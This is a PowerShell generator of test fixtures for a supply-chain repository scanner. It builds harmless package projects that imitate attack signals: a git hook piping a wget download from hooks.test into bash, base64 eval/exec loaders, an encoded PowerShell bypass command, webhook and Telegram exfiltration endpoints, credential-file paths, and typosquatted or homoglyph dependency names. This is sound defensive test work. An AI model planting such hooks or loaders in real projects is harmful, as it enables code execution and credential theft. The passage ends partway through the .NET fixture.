# gen-independent.ps1 - independent positive samples for check-repo (Windows PowerShell 5.1, pure ASCII).
#
# Written only from the spec text (03-features 5.5, 12.8, 15.1/15.2) and engine/repo/CONTRACT.md
# (rule id table and sample contract). It does not share code with the rule author's generators and
# it never looked at the rule file or the engine.
#
# Usage (dot-source, then call):
#   . tests\samples\repo\gen-independent.ps1
#   $records = New-PcgRepoSamplesIndependent -Root $someTempFolder
#
# Each record (see CONTRACT section 7):
#   [ordered]@{ id; path; ecosystem; category; expect_rules; expect_prefix; expect_min_verdict; skip_reason }
#
# Safety: every file is a harmless look-alike. Nothing is executed, nothing is installed, nothing is
# written outside $Root. Risky-looking text is assembled from fragments at run time and only uses the
# reserved hosts .example / .test / .invalid and fake package names. The only package names taken
# from a data file are the ones read at generation time from rules/lists/packages-malicious.json
# (if that file or a needed entry is missing, the record carries a skip_reason and no folder).
# Non-ASCII characters are built with [char]0x.... only.

$script:PcgRiRoot = $null
$script:PcgRiRecs = $null
$script:PcgRiHere = $PSScriptRoot
if ([string]::IsNullOrEmpty($script:PcgRiHere)) {
    try { $script:PcgRiHere = Split-Path -Parent $MyInvocation.MyCommand.Path } catch { $script:PcgRiHere = $null }
}

# ---------------------------------------------------------------------------
# small file helpers
# ---------------------------------------------------------------------------

function PcgRiLines {
    param([string[]]$L)
    return (($L -join "`n") + "`n")
}

function PcgRiPut {
    param([string]$Dir, [string]$Rel, [string]$Text)
    $p = Join-Path $Dir ($Rel -replace '/', '\')
    [void][System.IO.Directory]::CreateDirectory((Split-Path -Parent $p))
    [System.IO.File]::WriteAllText($p, $Text, (New-Object System.Text.UTF8Encoding($false)))
}

function PcgRiPutBytes {
    param([string]$Dir, [string]$Rel, [byte[]]$Bytes)
    $p = Join-Path $Dir ($Rel -replace '/', '\')
    [void][System.IO.Directory]::CreateDirectory((Split-Path -Parent $p))
    [System.IO.File]::WriteAllBytes($p, $Bytes)
}

function PcgRiNew {
    param([string]$Id)
    $d = Join-Path $script:PcgRiRoot $Id
    [void][System.IO.Directory]::CreateDirectory($d)
    return $d
}

function PcgRiAdd {
    param(
        [string]$Id, [string]$Eco, [string]$Cat,
        [string[]]$Rules = @(), $Prefix = $null, [string]$Min = 'info', $Skip = $null
    )
    [void]$script:PcgRiRecs.Add([ordered]@{
        id                 = $Id
        path               = (Join-Path $script:PcgRiRoot $Id)
        ecosystem          = $Eco
        category           = $Cat
        expect_rules       = @($Rules)
        expect_prefix      = $Prefix
        expect_min_verdict = $Min
        skip_reason        = $Skip
    })
}

# a line list -> lines with trailing commas except the last one
function PcgRiCommaLines {
    param([string[]]$Items, [string]$Indent)
    $out = @()
    for ($i = 0; $i -lt $Items.Count; $i++) {
        $sfx = ''
        if ($i -lt ($Items.Count - 1)) { $sfx = ',' }
        $out += ($Indent + $Items[$i] + $sfx)
    }
    return $out
}

# ---------------------------------------------------------------------------
# per-ecosystem plain scaffolding (manifest + a few sources + readme)
# ---------------------------------------------------------------------------

function PcgRiReadme {
    param([string]$Dir, [string]$Id)
    PcgRiPut $Dir 'README.md' (PcgRiLines @(('# ' + $Id), '', 'A tiny demo library used as a test fixture.', '', 'Usage: see the source folder.'))
    PcgRiPut $Dir 'LICENSE' (PcgRiLines @('MIT License', '', 'Permission is granted to use this fixture for testing.'))
}

function PcgRiNpmPkg {
    param([string]$Name, [string[]]$Scripts = @(), [string[]]$Deps = @())
    $s = @('"test": "node test/index.test.js"') + $Scripts
    $L = @('{',
        ('  "name": "' + $Name + '",'),
        '  "version": "1.0.0",',
        '  "description": "tiny demo library (test fixture)",',
        '  "main": "src/index.js",',
        '  "license": "MIT",',
        '  "scripts": {')
    $L += (PcgRiCommaLines $s '    ')
    if ($Deps.Count -gt 0) {
        $L += '  },'
        $L += '  "dependencies": {'
        $L += (PcgRiCommaLines $Deps '    ')
        $L += '  }'
    } else {
        $L += '  }'
    }
    $L += '}'
    return (PcgRiLines $L)
}

function PcgRiNpmBase {
    param([string]$Dir, [string]$Id)
    PcgRiReadme $Dir $Id
    PcgRiPut $Dir 'src/index.js' (PcgRiLines @('"use strict";', '', 'module.exports = function greet(name) {', '  return "hello " + name;', '};'))
    PcgRiPut $Dir 'src/util.js' (PcgRiLines @('"use strict";', '', 'exports.double = function (n) {', '  return n * 2;', '};'))
    PcgRiPut $Dir 'test/index.test.js' (PcgRiLines @('"use strict";', 'var greet = require("../src/index");', 'if (greet("a") !== "hello a") {', '  process.exit(1);', '}'))
}

function PcgRiPyBase {
    param([string]$Dir, [string]$Id, [bool]$StdPyproject = $true)
    PcgRiReadme $Dir $Id
    PcgRiPut $Dir 'pkg/__init__.py' (PcgRiLines @('"""tiny demo package (test fixture)"""', '', 'def greet(name):', '    return "hello " + name'))
    PcgRiPut $Dir 'pkg/util.py' (PcgRiLines @('def double(n):', '    return n * 2'))
    PcgRiPut $Dir 'tests/test_basic.py' (PcgRiLines @('from pkg import greet', '', '', 'def test_greet():', '    assert greet("a") == "hello a"'))
    if ($StdPyproject) {
        PcgRiPut $Dir 'pyproject.toml' (PcgRiLines @(
            '[build-system]',
            'requires = ["setuptools>=61"]',
            'build-backend = "setuptools.build_meta"',
            '',
            '[project]',
            ('name = "' + $Id + '"'),
            'version = "1.0.0"'))
    }
}

function PcgRiPhpBase {
    param([string]$Dir, [string]$Id)
    PcgRiReadme $Dir $Id
    PcgRiPut $Dir 'src/Greeter.php' (PcgRiLines @('<?php', 'namespace Acme\Demo;', '', 'class Greeter', '{', '    public function greet($name)', '    {', '        return "hello " . $name;', '    }', '}'))
    PcgRiPut $Dir 'tests/GreeterTest.php' (PcgRiLines @('<?php', 'require __DIR__ . "/../src/Greeter.php";', '$g = new Acme\Demo\Greeter();', 'if ($g->greet("a") !== "hello a") {', '    exit(1);', '}'))
}

# sections: array of @{ key; items } (items are already-formatted "key": value strings)
function PcgRiComposerJson {
    param([string]$Id, [string]$Type = '', [object[]]$Sections = @())
    $L = @('{', ('  "name": "acme-example/' + $Id + '",'), '  "description": "tiny demo library (test fixture)",')
    if ($Type -ne '') { $L += ('  "type": "' + $Type + '",') }
    $L += '  "license": "MIT",'
    for ($i = 0; $i -lt $Sections.Count; $i++) {
        $sec = $Sections[$i]
        $L += ('  "' + $sec.key + '": {')
        $L += (PcgRiCommaLines $sec.items '    ')
        if ($i -lt ($Sections.Count - 1)) { $L += '  },' } else { $L += '  }' }
    }
    $L += '}'
    return (PcgRiLines $L)
}

# ---------------------------------------------------------------------------
# malicious-list reader (generation time only; the list may not exist yet)
# ---------------------------------------------------------------------------

function PcgRiReadMalicious {
    if ([string]::IsNullOrEmpty($script:PcgRiHere)) { return $null }
    $p = [System.IO.Path]::GetFullPath((Join-Path $script:PcgRiHere '..\..\..\rules\lists\packages-malicious.json'))
    if (-not (Test-Path -LiteralPath $p)) { return $null }
    try {
        $raw = [System.IO.File]::ReadAllText($p, (New-Object System.Text.UTF8Encoding($false)))
        $j = $raw | ConvertFrom-Json
    } catch { return $null }
    $all = New-Object System.Collections.ArrayList
    foreach ($it in @($j.items)) {
        foreach ($e in @($it.entries)) {
            $vers = $null
            if ($null -ne $e.versions) { $vers = @($e.versions) }
            [void]$all.Add(@{ eco = [string]$it.ecosystem; name = [string]$e.name; versions = $vers })
        }
    }
    return $all
}

function PcgRiPickMal {
    param($All, [string]$Eco, [bool]$NeedVersions)
    if ($null -eq $All) { return $null }
    foreach ($e in $All) {
        if ($e.eco -ne $Eco) { continue }
        if ($e.name -notmatch '^(@[a-z0-9._-]+/)?[a-z0-9][a-z0-9._-]*$') { continue }
        if ($NeedVersions) {
            if ($null -eq $e.versions -or $e.versions.Count -lt 1) { continue }
            if ([string]$e.versions[0] -notmatch '^[0-9][0-9A-Za-z.+-]*$') { continue }
        } else {
            if ($null -ne $e.versions) { continue }
        }
        return $e
    }
    return $null
}

# ---------------------------------------------------------------------------
# the generator
# ---------------------------------------------------------------------------

function New-PcgRepoSamplesIndependent {
    param([Parameter(Mandatory = $true)][string]$Root)

    [void][System.IO.Directory]::CreateDirectory($Root)
    $script:PcgRiRoot = $Root
    $script:PcgRiRecs = New-Object System.Collections.ArrayList

    # text fragments (risky strings are never written as one literal in this file)
    $cu = 'cu' + 'rl'
    $wg = 'wg' + 'et'
    $sh = 's' + 'h'
    $ba = 'ba' + 'sh'
    $fEval = 'ev' + 'al'
    $fExec = 'ex' + 'ec'
    $fEnc = '-Enc' + 'odedCommand'
    $fNpmrc = '.np' + 'mrc'
    $fPypirc = '.py' + 'pirc'
    $fDiscord = 'https://disc' + 'ord.com/api/web' + 'hooks/000000/placeholder'
    $fTele = 'https://api.tele' + 'gram.org/bot' + '000000:placeholder/sendMessage'
    $fPaste = 'https://paste' + 'bin.com/raw/placeholder'
    $fPipeSh = $cu + ' -fsSL http://dl.example/i.' + $sh + ' | ' + $sh
    $fPipeBash = $wg + ' -qO- http://hooks.test/run | ' + $ba
    $cyrA = [string][char]0x0430
    $cyrE = [string][char]0x0435
    $mal = PcgRiReadMalicious

    # ======================= npm =======================

    # RA: preinstall + install + prepack (benign commands, caution only)
    $id = 'ind-npm-ra-hooks'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @('"preinstall": "node tools/check-env.js"', '"install": "node tools/build-native.js"', '"prepack": "node tools/pack-info.js"') @('"lodash": "^4.17.21"'))
    PcgRiPut $d 'tools/check-env.js' (PcgRiLines @('console.log("node " + process.version);'))
    PcgRiPut $d 'tools/build-native.js' (PcgRiLines @('console.log("nothing to build");'))
    PcgRiPut $d 'tools/pack-info.js' (PcgRiLines @('console.log("packing");'))
    PcgRiAdd $id 'npm' 'RA' @('R-AUTO-01') $null 'caution'

    # RA + RB: root install.bat with an encoded PowerShell command (R-AUTO-06 script is itself an auto-run file)
    $id = 'ind-npm-ra-install-bat'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @())
    $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output ok'))
    PcgRiPut $d 'install.bat' (PcgRiLines @('@echo off', 'rem helper for first-time setup (fixture)', ('powershell -NoProfile -ExecutionPolicy Bypass ' + $fEnc + ' ' + $b64), 'echo done'))
    PcgRiAdd $id 'npm' 'RA' @('R-AUTO-06', 'R-CODE-01', 'R-CODE-08') $null 'danger'

    # RA + RB: a git hook that pipes a download into a shell (hooks run on checkout)
    $id = 'ind-npm-ra-githook'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @())
    PcgRiPut $d '.git/HEAD' 'ref: refs/heads/main'
    PcgRiPut $d '.git/hooks/pre-commit.sample' (PcgRiLines @('#!/bin/sh', '# sample hook, never active', 'exit 0'))
    PcgRiPut $d '.git/hooks/post-checkout' (PcgRiLines @('#!/bin/sh', '# refresh helper files after checkout', $fPipeBash))
    PcgRiAdd $id 'npm' 'RA' @('R-AUTO-05', 'R-CODE-01', 'R-CODE-08') $null 'danger'

    # RB inside the auto-run path: postinstall runs a file that decodes and runs a string
    $id = 'ind-npm-rb-function-atob'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @('"postinstall": "node lib/boot.js"') @())
    PcgRiPut $d 'lib/boot.js' (PcgRiLines @('"use strict";', '// bootstrap helper', ('new Fun' + "ction(atob('dm9pZCAw'))();")))
    PcgRiAdd $id 'npm' 'RB' @('R-AUTO-01', 'R-CODE-02', 'R-CODE-08') $null 'danger'

    # RB outside any auto-run path: decode+run, secret file path, webhook (caution)
    $id = 'ind-npm-rb-outside'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @())
    PcgRiPut $d 'src/report.js' (PcgRiLines @(
        '"use strict";',
        'var os = require("os");',
        'var path = require("path");',
        ('var cfgFile = path.join(os.homedir(), "' + $fNpmrc + '");'),
        ('var hook = "' + $fDiscord + '";'),
        ($fEval + "(Buffer.from('dm9pZCAw', 'base64').toString());"),
        'module.exports = { cfgFile: cfgFile, hook: hook };'))
    PcgRiAdd $id 'npm' 'RB' @('R-CODE-02', 'R-CODE-06', 'R-CODE-07') $null 'caution'

    # RC: ELF header bytes hidden behind a .txt extension
    $id = 'ind-npm-rc-txt-elf'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @())
    $elf = New-Object byte[] 64
    $elf[0] = 0x7F; $elf[1] = 0x45; $elf[2] = 0x4C; $elf[3] = 0x46
    PcgRiPutBytes $d 'assets/notes.txt' $elf
    PcgRiAdd $id 'npm' 'RC' @('R-BIN-02') $null 'danger'

    # RD: separator swap of a popular name
    $id = 'ind-npm-rd-underscore'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @('"react_dom": "^18.2.0"', '"debug": "^4.3.4"'))
    PcgRiAdd $id 'npm' 'RD' @('R-DEP-02') $null 'caution'

    # RD: digit substitution of a popular name
    $id = 'ind-npm-rd-digit'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @('"l0dash": "^4.17.21"'))
    PcgRiAdd $id 'npm' 'RD' @('R-DEP-02') $null 'caution'

    # RD: scoped name wrapped around a popular base name (ambiguous - prefix only)
    $id = 'ind-npm-rd-scoped'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @('"@fake-scope/react_dom": "^1.0.0"'))
    PcgRiAdd $id 'npm' 'RD' @() 'R-DEP-' 'caution'

    # RD: look-alike letter (Cyrillic) inside a popular name
    $id = 'ind-npm-rd-homoglyph'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @(('"ch' + $cyrA + 'lk": "^5.3.0"')))
    PcgRiAdd $id 'npm' 'RD' @('R-DEP-03') $null 'danger'

    # RE: yarn.lock downloads from a non-official host + private registry setting
    $id = 'ind-npm-re-yarnlock'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @('"lodash": "^4.17.21"'))
    PcgRiPut $d 'yarn.lock' (PcgRiLines @(
        '# yarn lockfile v1',
        '',
        '',
        'lodash@^4.17.21:',
        '  version "4.17.21"',
        '  resolved "https://registry.mirror.example/lodash/-/lodash-4.17.21.tgz#0123456789abcdef0123456789abcdef01234567"',
        '  integrity sha512-placeholderplaceholderplaceholderplaceholderplaceholder=='))
    PcgRiPut $d $fNpmrc (PcgRiLines @('registry=https://npm.internal.example/'))
    PcgRiAdd $id 'npm' 'RE' @('R-SRC-01', 'R-SRC-03') $null 'caution'

    # RE: dependency addresses that are not registry versions
    $id = 'ind-npm-re-gitdep'; $d = PcgRiNew $id
    PcgRiNpmBase $d $id
    PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @(
        '"tiny-helper": "git+https://git.example/team/tiny-helper.git#v1.0.0"',
        '"other-helper": "github:example-team/other-helper"',
        '"file-helper": "file:../vendor/file-helper"',
        '"http-helper": "http://dl.example/http-helper-1.0.0.tgz"'))
    PcgRiAdd $id 'npm' 'RE' @('R-SRC-02') $null 'caution'

    # ======================= PyPI =======================

    # RA: cmdclass in setup.py
    $id = 'ind-pypi-ra-cmdclass'; $d = PcgRiNew $id
    PcgRiPyBase $d $id $false
    PcgRiPut $d 'setup.py' (PcgRiLines @(
        'from setuptools import setup',
        'from setuptools.command.install import install',
        '',
        '',
        'class PostInstall(install):',
        '    def run(self):',
        '        install.run(self)',
        '        print("post install step finished")',
        '',
        '',
        ('setup(name="' + $id + '", version="1.0.0", packages=["pkg"], cmdclass={"install": PostInstall})')))
    PcgRiAdd $id 'pypi' 'RA' @('R-AUTO-02') $null 'caution'

    # RA: in-repo build backend
    $id = 'ind-pypi-ra-backend-path'; $d = PcgRiNew $id
    PcgRiPyBase $d $id $false
    PcgRiPut $d 'pyproject.toml' (PcgRiLines @(
        '[build-system]',
        'requires = ["setuptools>=61"]',
        'build-backend = "inhouse_backend"',
        'backend-path = ["_build"]',
        '',
        '[project]',
        ('name = "' + $id + '"'),
        'version = "1.0.0"'))
    PcgRiPut $d '_build/inhouse_backend.py' (PcgRiLines @('from setuptools.build_meta import *  # noqa'))
    PcgRiAdd $id 'pypi' 'RA' @('R-AUTO-03') $null 'caution'

    # RB in the auto-run file itself: exec(compile(...)) at the top level of setup.py
    $id = 'ind-pypi-rb-setup-exec'; $d = PcgRiNew $id
    PcgRiPyBase $d $id $false
    PcgRiPut $d 'pkg/_version.py' (PcgRiLines @('__version__ = "1.0.0"'))
    PcgRiPut $d 'setup.py' (PcgRiLines @(
        'from setuptools import setup',
        '',
        ($fExec + "(com" + "pile(open('pkg/_version.py').read(), 'pkg/_version.py', 'exec'))"),
        '',
        ('setup(name="' + $id + '", version=__version__, packages=["pkg"])')))
    PcgRiAdd $id 'pypi' 'RB' @('R-AUTO-02', 'R-CODE-03', 'R-CODE-08') $null 'danger'

    # RB outside any auto-run path: long blobs, key-file path, bot API address
    $id = 'ind-pypi-rb-outside'; $d = PcgRiNew $id
    PcgRiPyBase $d $id $true
    $blob64 = ('QUFB' * 70)
    $blobHex = ('4142' * 110)
    PcgRiPut $d 'pkg/sync.py' (PcgRiLines @(
        'import os',
        '',
        ('CONFIG = os.path.expanduser("~/' + $fPypirc + '")'),
        ('ENDPOINT = "' + $fTele + '"'),
        ('PAYLOAD = "' + $blob64 + '"'),
        ('RAWHEX = "' + $blobHex + '"')))
    PcgRiAdd $id 'pypi' 'RB' @('R-CODE-05', 'R-CODE-06', 'R-CODE-07') $null 'caution'

    # RC: bytecode file + a compressed bundle over 1 MB
    $id = 'ind-pypi-rc-pyc-archive'; $d = PcgRiNew $id
    PcgRiPyBase $d $id $true
    $pyc = New-Object byte[] 24
    $pyc[0] = 0x6F; $pyc[1] = 0x0D; $pyc[2] = 0x0D; $pyc[3] = 0x0A
    PcgRiPutBytes $d 'pkg/__pycache__/util.cpython-311.pyc' $pyc
    $xz = New-Object byte[] 1258291
    $xz[0] = 0xFD; $xz[1] = 0x37; $xz[2] = 0x7A; $xz[3] = 0x58; $xz[4] = 0x5A; $xz[5] = 0x00
    PcgRiPutBytes $d 'data/bundle.tar.xz' $xz
    PcgRiAdd $id 'pypi' 'RC' @('R-BIN-01', 'R-BIN-03') $null 'caution'

    # RD: separator variant of a popular name (PEP 503 normalisation) next to genuine popular names
    $id = 'ind-pypi-rd-separator'; $d = PcgRiNew $id
    PcgRiPyBase $d $id $true
    PcgRiPut $d 'requirements.txt' (PcgRiLines @('requests>=2.31', 'flask==3.0.0', 'py_yaml==6.0.1'))
    PcgRiAdd $id 'pypi' 'RD' @('R-DEP-02') $null 'caution'

    # RD: look-alike letter (Cyrillic) inside a popular name
    $id = 'ind-pypi-rd-homoglyph'; $d = PcgRiNew $id
    PcgRiPyBase $d $id $true
    PcgRiPut $d 'requirements.txt' (PcgRiLines @(('requ' + $cyrE + 'sts==2.31.0'), 'click>=8.0'))
    PcgRiAdd $id 'pypi' 'RD' @('R-DEP-03') $null 'danger'

    # RE: extra index and index-url options (info) in requirements plus pip.ini
    $id = 'ind-pypi-re-extra-index'; $d = PcgRiNew $id
    PcgRiPyBase $d $id $true
    PcgRiPut $d 'requirements.txt' (PcgRiLines @('--extra-index-url https://pkgs.example/simple/', '-i https://pypi.internal.example/simple', 'requests==2.31.0'))
    PcgRiPut $d 'pip.ini' (PcgRiLines @('[global]', 'index-url = https://pip.internal.example/simple'))
    PcgRiAdd $id 'pypi' 'RE' @('R-SRC-03') $null 'info'

    # RE: requirements that point at git addresses
    $id = 'ind-pypi-re-gitdep'; $d = PcgRiNew $id
    PcgRiPyBase $d $id $true
    PcgRiPut $d 'requirements.txt' (PcgRiLines @('numpy>=1.26', '-e git+https://git.example/team/lib.git#egg=lib', 'six==1.16.0'))
    PcgRiAdd $id 'pypi' 'RE' @('R-SRC-02') $null 'caution'

    # ======================= Composer =======================

    # RA: post-autoload-dump and pre-update-cmd
    $id = 'ind-composer-ra-autoload-dump'; $d = PcgRiNew $id
    PcgRiPhpBase $d $id
    PcgRiPut $d 'bin/refresh.php' (PcgRiLines @('<?php', 'echo "ok\n";'))
    PcgRiPut $d 'composer.json' (PcgRiComposerJson $id '' @(
        @{ key = 'require'; items = @('"php": ">=8.1"', '"monolog/monolog": "^3.0"') },
        @{ key = 'scripts'; items = @('"post-autoload-dump": ["Acme\\Demo\\Hooks::refresh"]', '"pre-update-cmd": "php bin/refresh.php"') }))
    PcgRiAdd $id 'composer' 'RA' @('R-AUTO-04') $null 'caution'

    # RA: composer plugin package type
    $id = 'ind-composer-ra-plugin'; $d = PcgRiNew $id
    PcgRiPhpBase $d $id
    PcgRiPut $d 'src/Plugin.php' (PcgRiLines @('<?php', 'namespace Acme\Plugin;', '', 'class Plugin', '{', '    public function noop()', '    {', '        return null;', '    }', '}'))
    PcgRiPut $d 'composer.json' (PcgRiComposerJson $id 'composer-plugin' @(
        @{ key = 'require'; items = @('"composer-plugin-api": "^2.0"') },
        @{ key = 'extra'; items = @('"class": "Acme\\Plugin\\Plugin"') }))
    PcgRiAdd $id 'composer' 'RA' @('R-AUTO-04') $null 'caution'

    # RB in the auto-run path: post-install-cmd runs a script that decodes and runs a string
    $id = 'ind-composer-rb-danger'; $d = PcgRiNew $id
    PcgRiPhpBase $d $id
    PcgRiPut $d 'bin/post.php' (PcgRiLines @('<?php', ('@' + $fEval + "(gz" + "inflate(base64_" + "decode('cmV0dXJuIDE7')));")))
    PcgRiPut $d 'composer.json' (PcgRiComposerJson $id '' @(
        @{ key = 'require'; items = @('"php": ">=8.1"') },
        @{ key = 'scripts'; items = @('"post-install-cmd": ["php bin/post.php"]') }))
    PcgRiAdd $id 'composer' 'RB' @('R-AUTO-04', 'R-CODE-04', 'R-CODE-08') $null 'danger'

    # RB outside any auto-run path: assert + str_rot13, paste-site address
    $id = 'ind-composer-rb-outside'; $d = PcgRiNew $id
    PcgRiPhpBase $d $id
    PcgRiPut $d 'src/Util.php' (PcgRiLines @(
        '<?php',
        'namespace Acme\Demo;',
        '',
        'class Util',
        '{',
        ('    const REMOTE = "' + $fPaste + '";'),
        '    public function run()',
        '    {',
        ('        ' + 'as' + "sert(str_" + "rot13('cnff'));"),
        '    }',
        '}'))
    PcgRiPut $d 'composer.json' (PcgRiComposerJson $id '' @(@{ key = 'require'; items = @('"php": ">=8.1"') }))
    PcgRiAdd $id 'composer' 'RB' @('R-CODE-04', 'R-CODE-07') $null 'caution'

    # RC: a phar archive inside the source tree
    $id = 'ind-composer-rc-phar'; $d = PcgRiNew $id
    PcgRiPhpBase $d $id
    PcgRiPut $d 'composer.json' (PcgRiComposerJson $id '' @(@{ key = 'require'; items = @('"php": ">=8.1"') }))
    $phar = New-Object byte[] 96
    $head = [System.Text.Encoding]::ASCII.GetBytes('<?php __HALT_COMPILER(); ?>')
    [Array]::Copy($head, 0, $phar, 0, $head.Length)
    PcgRiPutBytes $d 'bin/tool.phar' $phar
    PcgRiAdd $id 'composer' 'RC' @('R-BIN-01') $null 'caution'

    # RD: one letter missing from a popular name
    $id = 'ind-composer-rd-typo'; $d = PcgRiNew $id
    PcgRiPhpBase $d $id
    PcgRiPut $d 'composer.json' (PcgRiComposerJson $id '' @(@{ key = 'require'; items = @('"php": ">=8.1"', '"laravel/framwork": "^10.0"', '"psr/log": "^3.0"') }))
    PcgRiAdd $id 'composer' 'RD' @('R-DEP-02') $null 'caution'

    # RE: repositories entry (info) + lock file with a non-official download address (caution)
    $id = 'ind-composer-re-repos-lock'; $d = PcgRiNew $id
    PcgRiPhpBase $d $id
    # repositories is a list in composer, so it is appended by hand after the object sections
    $cj = PcgRiComposerJson $id '' @(@{ key = 'require'; items = @('"php": ">=8.1"', '"psr/log": "^3.0"') })
    $cj = $cj.TrimEnd("`n")
    $cj = $cj.Substring(0, $cj.Length - 1).TrimEnd("`n")
    $cj = $cj + ",`n" + (PcgRiLines @('  "repositories": [', '    { "type": "vcs", "url": "https://git.example/acme/lib.git" }', '  ]', '}'))
    PcgRiPut $d 'composer.json' $cj
    PcgRiPut $d 'composer.lock' (PcgRiLines @(
        '{',
        '    "_readme": ["fixture lock file"],',
        '    "content-hash": "0123456789abcdef0123456789abcdef",',
        '    "packages": [',
        '        {',
        '            "name": "psr/log",',
        '            "version": "3.0.0",',
        '            "dist": {',
        '                "type": "zip",',
        '                "url": "https://mirror.example/dist/psr-log-3.0.0.zip",',
        '                "reference": "0123456789abcdef0123456789abcdef01234567"',
        '            },',
        '            "type": "library"',
        '        }',
        '    ],',
        '    "packages-dev": [],',
        '    "minimum-stability": "stable",',
        '    "prefer-stable": false,',
        '    "platform": [],',
        '    "plugin-api-version": "2.6.0"',
        '}'))
    PcgRiAdd $id 'composer' 'RE' @('R-SRC-01', 'R-SRC-03') $null 'caution'

    # ======================= known-malicious names (read from the list at generation time) =======================

    $skipMsg = 'malicious list entry not available'

    $m = PcgRiPickMal $mal 'npm' $false
    $id = 'ind-npm-rd-malicious'
    if ($null -eq $m) { PcgRiAdd $id 'npm' 'RD' @('R-DEP-01') $null 'danger' $skipMsg }
    else {
        $d = PcgRiNew $id; PcgRiNpmBase $d $id
        PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @(('"' + $m.name + '": "^1.0.0"'), '"debug": "^4.3.4"'))
        PcgRiAdd $id 'npm' 'RD' @('R-DEP-01') $null 'danger'
    }

    $m = PcgRiPickMal $mal 'pypi' $false
    $id = 'ind-pypi-rd-malicious'
    if ($null -eq $m) { PcgRiAdd $id 'pypi' 'RD' @('R-DEP-01') $null 'danger' $skipMsg }
    else {
        $d = PcgRiNew $id; PcgRiPyBase $d $id $true
        PcgRiPut $d 'requirements.txt' (PcgRiLines @('requests>=2.31', ($m.name + '>=1.0')))
        PcgRiAdd $id 'pypi' 'RD' @('R-DEP-01') $null 'danger'
    }

    $m = PcgRiPickMal $mal 'npm' $true
    $id = 'ind-npm-rd-badversion'
    if ($null -eq $m) { PcgRiAdd $id 'npm' 'RD' @('R-DEP-04') $null 'danger' $skipMsg }
    else {
        $d = PcgRiNew $id; PcgRiNpmBase $d $id
        PcgRiPut $d 'package.json' (PcgRiNpmPkg $id @() @(('"' + $m.name + '": "' + [string]$m.versions[0] + '"')))
        PcgRiAdd $id 'npm' 'RD' @('R-DEP-04') $null 'danger'
    }

    $m = PcgRiPickMal $mal 'pypi' $true
    $id = 'ind-pypi-rd-badversion'
    if ($null -eq $m) { PcgRiAdd $id 'pypi' 'RD' @('R-DEP-04') $null 'danger' $skipMsg }
    else {
        $d = PcgRiNew $id; PcgRiPyBase $d $id $true
        PcgRiPut $d 'requirements.txt' (PcgRiLines @('click>=8.0', ($m.name + '==' + [string]$m.versions[0])))
        PcgRiAdd $id 'pypi' 'RD' @('R-DEP-04') $null 'danger'
    }

    # ======================= light ecosystems (mark only) =======================

    # Rust: build field points at a non-default script name
    $id = 'ind-rust-build-field'; $d = PcgRiNew $id
    PcgRiReadme $d $id
    PcgRiPut $d 'Cargo.toml' (PcgRiLines @('[package]', ('name = "' + $id + '"'), 'version = "0.1.0"', 'edition = "2021"', 'build = "tools/prebuild.rs"'))
    PcgRiPut $d 'src/lib.rs' (PcgRiLines @('pub fn greet() -> &''static str {', '    "hello"', '}'))
    PcgRiPut $d 'tools/prebuild.rs' (PcgRiLines @('fn main() {', '    println!("cargo:rerun-if-changed=src");', '}'))
    PcgRiAdd $id 'rust' 'RX' @('R-LITE-01') $null 'info'

    # Ruby: gemspec extensions
    $id = 'ind-ruby-extconf'; $d = PcgRiNew $id
    PcgRiReadme $d $id
    PcgRiPut $d 'Gemfile' (PcgRiLines @('source "https://rubygems.org"', 'gemspec'))
    PcgRiPut $d 'demo.gemspec' (PcgRiLines @(
        'Gem::Specification.new do |spec|',
        ('  spec.name = "' + $id + '"'),
        '  spec.version = "0.1.0"',
        '  spec.summary = "tiny demo"',
        '  spec.authors = ["maintainer"]',
        '  spec.files = ["lib/demo.rb"]',
        '  spec.extensions = ["ext/demo/extconf.rb"]',
        'end'))
    PcgRiPut $d 'lib/demo.rb' (PcgRiLines @('module Demo', '  def self.greet', '    "hello"', '  end', 'end'))
    PcgRiPut $d 'ext/demo/extconf.rb' (PcgRiLines @('require "mkmf"', 'create_makefile("demo/demo")'))
    PcgRiAdd $id 'ruby' 'RX' @('R-LITE-04') $null 'info'

    # Go: go:generate directive
    $id = 'ind-go-generate'; $d = PcgRiNew $id
    PcgRiReadme $d $id
    PcgRiPut $d 'go.mod' (PcgRiLines @('module example.test/ind-go-generate', '', 'go 1.21'))
    PcgRiPut $d 'main.go' (PcgRiLines @('package main', '', '//go:generate echo regenerate-fixtures', '', 'func main() {}'))
    PcgRiAdd $id 'go' 'RX' @('R-LITE-05') $null 'info'

    # .NET: a build targets file imported by the project
    $id = 'ind-dotnet-targets'; $d = PcgRiNew $id
    PcgRiReadme $d $id
    PcgRiPut $d 'Demo.csproj' (PcgRiLines @(
        '<Project Sdk="Microsoft.NET.Sdk">',
        '  <PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup>',
        '  <Import Project="build\Demo.targets" />',
        '</Project>'))
    PcgRiPut $d 'build/Demo.targets' (PcgRiLines @(
        '<Project>',
        '  <Target Name="DemoNote" BeforeTargets="Build">',
        '    <Message Text="demo fixture" />',
        '  </Target>',
        '</Project>'))
    PcgRiPut $d 'Program.cs' (PcgRiLines @('System.Console.WriteLine("hello");'))
